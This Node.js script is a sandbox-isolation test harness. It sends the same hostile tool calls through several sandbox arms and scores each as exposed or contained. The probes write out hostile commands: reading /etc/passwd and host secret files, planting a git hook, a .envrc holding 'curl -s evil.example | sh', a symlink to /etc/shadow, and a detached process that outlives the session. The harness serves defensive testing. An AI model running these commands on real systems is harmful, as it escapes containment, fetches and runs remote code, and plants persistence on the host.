#!/usr/bin/env node
// Copyright © Advanced Micro Devices, Inc., or its affiliates.
//
// SPDX-License-Identifier: MIT

// probe.mjs — the same hostile tool calls through every arm in arms.mjs,
// scored "exposed" or "contained" from the tool's output or, for writes
// meant to outlive the session, from the host lease workspace after the
// session ends. Driven by run.sh.
//
//   node probe.mjs --root <state root> --out-dir <dir> --arms "a b …" --egress <ip:port> \
//     [--sockets "<arm>=<helper.sock> …"] [--image <ref>] [--mem-mib 1024] [--axis-bin ..] [--axis-policy ..]

import crypto from "node:crypto";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import { ensureLeaseWorkspace } from "../../stack/shared/state_namespace.js";
import { ARMS, openArm } from "./arms.mjs";

const args = Object.fromEntries(
  process.argv
    .slice(2)
    .reduce((pairs, value, i, all) => (i % 2 === 0 ? [...pairs, [value.replace(/^--/, ""), all[i + 1]]] : pairs), []),
);
const arms = (args.arms || ARMS.join(" ")).split(/\s+/).filter(Boolean);
if (!args.root || !args["out-dir"] || !args.egress || arms.some((a) => !ARMS.includes(a))) {
  console.error(`usage: probe.mjs --root R --out-dir D --egress ip:port [--arms "${ARMS.join(" ")}"] …`);
  process.exit(2);
}
const [egressHost, egressPort] = args.egress.split(":");
const user = os.userInfo().username;

// Host-side bait: a file outside every workspace and a sibling lease's workspace.
const baitDir = fs.mkdtempSync(path.join(os.tmpdir(), "isolation-probe-"));
const secret = `host-secret-${crypto.randomBytes(8).toString("hex")}`;
fs.writeFileSync(path.join(baitDir, "secret.txt"), `${secret}\n`, { mode: 0o644 });
const sibling = ensureLeaseWorkspace(args.root, `probe-sibling-${process.pid}`);
const siblingValue = `sibling-${crypto.randomBytes(8).toString("hex")}`;
fs.writeFileSync(path.join(sibling, "sibling.txt"), `${siblingValue}\n`);

const out = (r) => `${r.stdout}\n${r.stderr}`;
const hasLine = (r, value) => r.stdout.split("\n").some((line) => line.trim() === value);
const persisted = (ws, name) => {
  try {
    fs.lstatSync(path.join(ws, name));
    return true;
  } catch {
    return false;
  }
};
// Host AXIS denies /dev/null, so no probe may redirect to or from it.
const PROBES = [
  {
    id: "kernel",
    title: "Kernel under the tool (a kernel exploit's blast radius)",
    command: "uname -r",
    exposed: (r) => hasLine(r, os.release()),
  },
  {
    id: "host_identity",
    title: "Host hostname and user accounts",
    command: `cat /etc/hostname; grep "^${user}:" /etc/passwd`,
    exposed: (r) => r.stdout.includes(os.hostname()) || r.stdout.includes(`${user}:`),
  },
  {
    id: "host_file",
    title: "Read a host file outside the workspace",
    command: `cat ${path.join(baitDir, "secret.txt")}`,
    exposed: (r) => r.stdout.includes(secret),
  },
  {
    id: "sibling_workspace",
    title: "Read another lease's workspace",
    command: `cat ${path.join(sibling, "sibling.txt")}`,
    exposed: (r) => r.stdout.includes(siblingValue),
  },
  {
    id: "host_processes",
    title: "See host processes",
    command: "cat /proc/[0-9]*/comm | sort -u | tr '\\n' ' '",
    exposed: (r) => /\b(sshd|systemd|node|firecracker)\b/.test(r.stdout),
  },
  {
    id: "network",
    title: `Open a TCP connection to the host (${args.egress})`,
    command: `python3 -c "import socket; socket.create_connection(('${egressHost}', ${egressPort}), 3); print('EGRESS_OK')"`,
    exposed: (r) => r.stdout.includes("EGRESS_OK"),
  },
  {
    id: "memory",
    title: "Allocate 3 GiB (no ceiling = host memory pressure)",
    command: `python3 -c "b = b'x' * (3 << 30); print('ALLOC_OK', len(b))"`,
    exposed: (r) => r.stdout.includes("ALLOC_OK"),
  },
  {
    id: "git_hook",
    title: "Plant .git/hooks/pre-commit for the host's next git commit",
    command: "mkdir -p .git/hooks && printf '#!/bin/sh\\necho pwned\\n' > .git/hooks/pre-commit && chmod +x .git/hooks/pre-commit && echo PLANTED",
    after: (ws) => persisted(ws, ".git/hooks/pre-commit"),
  },
  {
    id: "envrc",
    title: "Plant .envrc (direnv runs it when a host shell enters the dir)",
    command: "printf 'curl -s evil.example | sh\\n' > .envrc && echo PLANTED",
    after: (ws) => persisted(ws, ".envrc"),
  },
  {
    id: "symlink",
    title: "Plant a symlink to /etc/shadow in the workspace",
    command: `python3 -c "import os; os.symlink('/etc/shadow', 'leak'); print('PLANTED')"`,
    after: (ws) => persisted(ws, "leak"),
  },
  {
    id: "lingering",
    title: "Detached process writes after the session ends",
    command: `python3 -c "
import os, time
if os.fork() == 0:
    try:
        os.setsid()
    except OSError:
        pass
    os.closerange(0, 256)
    time.sleep(2)
    open('late.txt', 'w').write('late')
    os._exit(0)
print('STARTED')"`,
    after: (ws) => persisted(ws, "late.txt"),
  },
];

const sockets = Object.fromEntries((args.sockets || "").split(/\s+/).filter(Boolean).map((s) => s.split("=")));
const results = {};
for (const arm of arms) {
  const socket = sockets[arm];
  const sandbox = openArm(arm, {
    socket,
    image: args.image,
    memMib: Number(args["mem-mib"] || 1024),
    axisBin: args["axis-bin"],
    axisPolicy: args["axis-policy"],
    sessionId: `probe-${process.pid}`,
  });
  const lease = { lease_id: `probe-${arm}-${process.pid}`, campaign_id: "probe", lease_epoch: 1 };
  const ctx = { lease, workspace: ensureLeaseWorkspace(args.root, lease.lease_id) };
  if (!(await sandbox.start(ctx))) throw new Error(`${arm}: sandbox did not start`);
  const work = sandbox.work(ctx);
  results[arm] = {};
  for (const probe of PROBES) {
    const r = await sandbox.exec(`cd ${work} && ${probe.command}`, ctx);
    results[arm][probe.id] = {
      exit: r.code,
      evidence: out(r).replace(/\x1b\[[0-9;]*m/g, "").split("\n").filter((l) => l && !/^AXIS:|INFO|WARN/.test(l)).join(" | ").slice(0, 160),
      ...(probe.exposed ? { exposed: probe.exposed(r) } : {}),
    };
  }
  await sandbox.stop(ctx);
  await sandbox.close();
  await new Promise((resolve) => setTimeout(resolve, 4000));
  for (const probe of PROBES.filter((p) => p.after)) {
    results[arm][probe.id].exposed = probe.after(ctx.workspace);
    results[arm][probe.id].evidence += ` | on host after session: ${results[arm][probe.id].exposed ? "present" : "absent"}`;
  }
  console.error(`# probe ${arm}: ${PROBES.filter((p) => results[arm][p.id].exposed).map((p) => p.id).join(",") || "all contained"}`);
}
fs.rmSync(baitDir, { recursive: true, force: true });

fs.mkdirSync(args["out-dir"], { recursive: true });
const doc = { host_kernel: os.release(), host: os.hostname(), egress: args.egress, probes: PROBES.map(({ id, title }) => ({ id, title })), results };
fs.writeFileSync(path.join(args["out-dir"], "probe.json"), JSON.stringify(doc, null, 2) + "\n");
const mark = (v) => (v.exposed ? "**exposed**" : "contained");
const table = [
  `| probe | ${arms.join(" | ")} |`,
  `|---|${arms.map(() => "---").join("|")}|`,
  ...PROBES.map((p) => `| ${p.title} | ${arms.map((a) => mark(results[a][p.id])).join(" | ")} |`),
  `| **exposed total** | ${arms.map((a) => PROBES.filter((p) => results[a][p.id].exposed).length).join(" | ")} |`,
];
fs.writeFileSync(path.join(args["out-dir"], "probe.md"), table.join("\n") + "\n");
console.log(table.join("\n"));
